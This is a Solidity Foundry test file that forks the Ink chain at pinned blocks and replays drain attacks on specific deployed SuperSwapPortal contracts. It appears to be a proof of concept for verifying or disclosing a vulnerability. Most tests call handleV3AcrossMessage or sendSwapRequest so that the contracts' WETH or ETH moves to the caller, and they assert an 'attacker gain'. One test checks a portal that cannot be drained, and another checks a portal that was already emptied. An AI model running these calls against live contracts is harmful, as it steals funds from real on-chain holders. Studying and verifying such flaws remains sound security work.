// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import { Test } from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface ISpokePool {
    function deposit(
        bytes32 depositor, bytes32 recipient, bytes32 inputToken, bytes32 outputToken,
        uint256 inputAmount, uint256 outputAmount, uint256 destinationChainId,
        bytes32 exclusiveRelayer, uint32 quoteTimestamp, uint32 fillDeadline,
        uint32 exclusivityDeadline, bytes calldata message
    ) external payable;
}

struct SpokePoolDepositData {
    bytes32 depositor;
    bytes32 recipient;
    bytes32 inputToken;
    bytes32 outputToken;
    uint256 inputAmount;
    uint256 outputAmount;
    uint256 destinationChainId;
    bytes32 exclusiveRelayer;
    uint32 quoteTimestamp;
    uint32 fillDeadline;
    uint32 exclusivityDeadline;
    bytes message;
}

interface ISuperSwapPortalLegacy {
    function handleV3AcrossMessage(address tokenSent, uint256 amount, address relayer, bytes calldata message) external payable;
    function sendSwapRequest(address tokenIn, uint256 amountIn, bytes calldata originData, SpokePoolDepositData calldata spokePoolData) external payable;
}

contract FreshState237Test is Test {
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant SPOKE = 0xeF684C38F94F48775959ECf2012D7E864ffb9dd4;
    address constant PORTAL_8763 = 0x8763Be3Fb81DBA2e6773Ca7447d94AdB23161E6e;
    address constant PORTAL_51D3 = 0x51d3f0ecd9fd194eB3cF3aB177241AfEcE4d5494;
    address constant PORTAL_8AF18 = 0x8aF18b5B4d31D2479d5dB70CbEa34c788BdBC505;
    address constant PORTAL_6B2D = 0x6B2D07A679eCCE149917Aa48a8B378c6FB2fA0ba;
    uint256 constant FRESH_PIN = 65094680;
    uint256 constant DOSSIER_PIN = 64914560;
    uint256 constant PRE_DRAIN_PIN = 64914521;

    receive() external payable {}

    function _fork(uint256 blockNumber) internal {
        vm.createSelectFork("https://rpc-qnd.inkonchain.com", blockNumber);
    }

    function _toBytes32(address a) internal pure returns (bytes32) {
        return bytes32(uint256(uint160(a)));
    }

    function test_fresh_8763_is_already_drained() public {
        _fork(FRESH_PIN);
        assertEq(IERC20(WETH).balanceOf(PORTAL_8763), 0, "0x8763 WETH is 0 at fresh pin");
        // Replaying the drain call with the historical amount must revert (insufficient WETH).
        bytes memory message = abi.encodePacked(WETH, address(this));
        vm.expectRevert();
        ISuperSwapPortalLegacy(PORTAL_8763).handleV3AcrossMessage(WETH, 999_681_582_479_183, address(this), message);
    }

    function test_fresh_51d3_emptyOriginDataStillSpendsPortalEth() public {
        _fork(FRESH_PIN);
        uint256 portalEth = PORTAL_51D3.balance;
        assertEq(portalEth, 69_858_300_865_675, "portal ETH amount");
        uint256 spokeBefore = IERC20(WETH).balanceOf(SPOKE);
        SpokePoolDepositData memory d = SpokePoolDepositData({
            depositor: _toBytes32(address(this)),
            recipient: _toBytes32(address(this)),
            inputToken: _toBytes32(WETH),
            outputToken: _toBytes32(WETH),
            inputAmount: portalEth,
            outputAmount: portalEth,
            destinationChainId: 8453,
            exclusiveRelayer: bytes32(0),
            quoteTimestamp: uint32(block.timestamp),
            fillDeadline: uint32(block.timestamp + 1800),
            exclusivityDeadline: 0,
            message: ""
        });
        uint256 g0 = gasleft();
        ISuperSwapPortalLegacy(PORTAL_51D3).sendSwapRequest(address(0), 0, "", d);
        emit log_named_uint("gas used 51d3 path", g0 - gasleft());
        assertEq(PORTAL_51D3.balance, 0, "portal ETH drained into deposit");
        assertEq(IERC20(WETH).balanceOf(SPOKE) - spokeBefore, portalEth, "SpokePool WETH delta");
    }

    function test_fresh_negative_6b2d_notDrainable() public {
        _fork(FRESH_PIN);
        uint256 bal = IERC20(WETH).balanceOf(PORTAL_6B2D);
        assertEq(bal, 1_999_474_424_265_647, "0x6b2d WETH balance");
        uint256 attackerBefore = IERC20(WETH).balanceOf(address(this));
        bytes memory message = abi.encodePacked(WETH, address(this));
        try ISuperSwapPortalLegacy(PORTAL_6B2D).handleV3AcrossMessage(WETH, bal, address(this), message) {} catch {}
        assertEq(IERC20(WETH).balanceOf(PORTAL_6B2D), bal, "0x6b2d WETH unchanged");
        assertEq(IERC20(WETH).balanceOf(address(this)), attackerBefore, "attacker gained 0");
    }

    function test_dossier_pin_8763_stillFunded_thenDrainable() public {
        _fork(DOSSIER_PIN);
        uint256 bal = IERC20(WETH).balanceOf(PORTAL_8763);
        assertEq(bal, 999_681_582_479_183, "dossier pin balance");
        uint256 beforeBal = IERC20(WETH).balanceOf(address(this));
        bytes memory message = abi.encodePacked(WETH, address(this));
        ISuperSwapPortalLegacy(PORTAL_8763).handleV3AcrossMessage(WETH, bal, address(this), message);
        assertEq(IERC20(WETH).balanceOf(PORTAL_8763), 0, "0x8763 drained in historical fork");
        assertEq(IERC20(WETH).balanceOf(address(this)) - beforeBal, bal, "attacker gain historical");
    }

    function test_historical_8af18_preDrain() public {
        _fork(PRE_DRAIN_PIN);
        uint256 bal = IERC20(WETH).balanceOf(PORTAL_8AF18);
        assertEq(bal, 999_685_837_086_943, "0x8af18 pre-drain balance");
        uint256 beforeBal = IERC20(WETH).balanceOf(address(this));
        bytes memory message = abi.encodePacked(WETH, address(this));
        ISuperSwapPortalLegacy(PORTAL_8AF18).handleV3AcrossMessage(WETH, bal, address(this), message);
        assertEq(IERC20(WETH).balanceOf(PORTAL_8AF18), 0, "0x8af18 drained");
        assertEq(IERC20(WETH).balanceOf(address(this)) - beforeBal, bal, "attacker gain 8af18");
    }
}
